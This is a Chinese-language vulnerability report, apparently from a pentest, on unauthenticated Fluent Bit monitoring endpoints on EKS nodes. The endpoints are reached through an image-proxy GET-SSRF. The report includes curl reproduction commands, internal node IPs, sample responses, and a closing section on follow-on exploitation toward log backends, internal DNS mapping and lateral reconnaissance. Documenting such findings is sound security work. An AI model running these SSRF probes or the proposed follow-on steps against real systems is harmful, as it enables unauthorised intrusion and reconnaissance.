# EKS 节点 Fluent Bit 监控面无鉴权（经图片代理 GET-SSRF）

## 0. 结论
生产 EKS 全节点以 DaemonSet + hostNetwork 部署 Fluent Bit 4.1.1，其
- `:2020` HTTP_Server（FLB_HAVE_HTTP_SERVER）
- `:2021` prometheus_exporter 输出插件

均无认证。通过站点的匿名 GET-SSRF（图片代理）可批量匿名读取版本、日志流水线插件拓扑、
处理量、chunk backlog 与节点内网 DNS 名。影响限于监控/拓扑信息泄露（未见凭据、DSN、日志正文）。

## 1. 前置条件
1) 站上存在「url 参数驱动、回显上游 2xx 响应体」的匿名 GET-SSRF：
   `GET https://<site>/cdn/images/<任意随机hash>/?url=<URL编码的内网URL>`
   - hash 只是缓存键；换随机值可避开 md5(url) 缓存命中
   - 本机若配系统代理，必须 `curl --noproxy '*'`
2) SSRF 出口网络可达目标节点 IP 的 2020/2021。
3) 节点 IP 来源：内网 Prometheus 的 `kube_node_info` / `kube_pod_info`（hostNetwork 下 pod IP = node IP）。
   不要穷举，先取节点清单。

## 2. 端点清单与判据

| 路径 | 期望 | 判据 |
|---|---|---|
| `:2020/api/v1/health` | 200 JSON | 首键 `fluent-bit`，含 `version` / `edition` / `flags` |
| `:2020/api/v1/uptime` | 200 JSON | 秒数 |
| `:2020/api/v1/plugins` | 200 JSON | 插件名与实例 |
| `:2020/api/v1/metrics` | 200 JSON | `input`/`filter`/`output` 三组实例，含 records/bytes |
| `:2020/api/v1/metrics/prometheus` | 200 text | Prometheus 文本格式同源数据 |
| `:2020/api/v1/storage` | 200 JSON | `storage_layer.chunks` 与 `input_chunks.*.status`（mem_size/mem_limit） |
| `:2021/metrics` | 200 text | `fluentbit_*` 指标族，`hostname="ip-10-3-x-y.<region>.compute.internal"` |

## 3. 复现命令（匿名，无 Cookie / 无认证头）

```bash
SITE='https://<site>'
NODE='10.3.x.y'   # 生产 EKS 节点 IP

# 1) 版本指纹
curl -sS --noproxy '*' -G "$SITE/cdn/images/probe$(date +%s)/" \
  --data-urlencode "url=http://$NODE:2020/api/v1/health"

# 2) 日志流水线插件与处理量（outputs 暴露后送目标类型）
curl -sS --noproxy '*' -G "$SITE/cdn/images/probe2$(date +%s)/" \
  --data-urlencode "url=http://$NODE:2020/api/v1/metrics"

# 3) chunk / backlog
curl -sS --noproxy '*' -G "$SITE/cdn/images/probe3$(date +%s)/" \
  --data-urlencode "url=http://$NODE:2020/api/v1/storage"

# 4) 节点内网主机名 + 全量指标
curl -sS --noproxy '*' -G "$SITE/cdn/images/probe4$(date +%s)/" \
  --data-urlencode "url=http://$NODE:2021/metrics" | grep -E 'fluentbit_(uptime|build_info)'
```

### 实测回显（脱敏摘要）
- `:2020/api/v1/health` → 200 / 1058B
  `{"fluent-bit":{"version":"4.1.1","edition":"Community","flags":["FLB_HAVE_HTTP_SERVER",...]}}`
- `:2020/api/v1/metrics` → 200 / 2284B
  `input.tail.1{records=2301214934, bytes=801934462583}`；
  `filter`: kubernetes.0 / lua.3 / aws.6 / aws.7 等 8 个实例；
  `output`: `prometheus_exporter.0`、`es.1`、`s3.2`
- `:2020/api/v1/storage` → 200 / 1706B（chunk 与 backlog 状态）
- `:2021/metrics` → 200 / 41048B（单节点），含
  `fluentbit_uptime{hostname="ip-10-3-<x>-<y>.<region>.compute.internal"} 4667100`

## 4. 批量与拓扑确认
对多台节点重复 1)/4)，比对 `version` 与插件实例命名一致 → 判定为覆盖全节点的 DaemonSet 面。
本次在 8 台节点（10.3.80.144 / .72.161 / .53.114 / .120.140 / .55.132 / .50.10 / .56.97 / .78.162）
交叉核对一致，推论该面覆盖约 163 台节点。

## 5. 伪阳性与边界（重要）
- 4.1.1 **不存在** `/api/v1/config`。未注册路由统一回退 health JSON：
  `/api/v1/config`、`/api/v1/bogus_zzz` 返回与 `/api/v1/health` **完全相同**的 1058B
  （sha256 一致）。→ 看到 200 不能当"读到配置"，必须比对 body 指纹。
- 因此本型**拿不到** ES/S3 连接串、账号口令；不要按"配置泄露"上报。
- 同主机 `:24220/`、`:2022/` 返回品牌 404 页（非 Fluent Bit），不要误判。

## 6. 常见失败原因
1. `:2021` 连接被拒 —— 该集群未启用 prometheus_exporter，或只绑 localhost。
2. `:2020` 超时 —— NetworkPolicy / 安全组拦截；与代理侧 502（出口不可达）区分：先打一个已知可达的内网端点做对照。
3. 响应不随 hash 变化 —— 该代理按 URL 缓存，改用随机 hash 或加随机 query。
4. 系统代理干扰 —— 忘加 `--noproxy '*'`，把 502/截断当成目标不可达。

## 7. 后续利用方向
- 用 outputs（如 es.1 / s3.2）定位日志后端，转向对 ES/S3 的定向测试；
- 用 hostname 标签批量建立 节点 IP ↔ 内网 DNS 映射，为内网寻址与横向提供情报；
- 结合内网 Prometheus 的 pod IP 清单，对其他 hostNetwork 监控端口（node-exporter、kubelet 等）做同类只读收割。
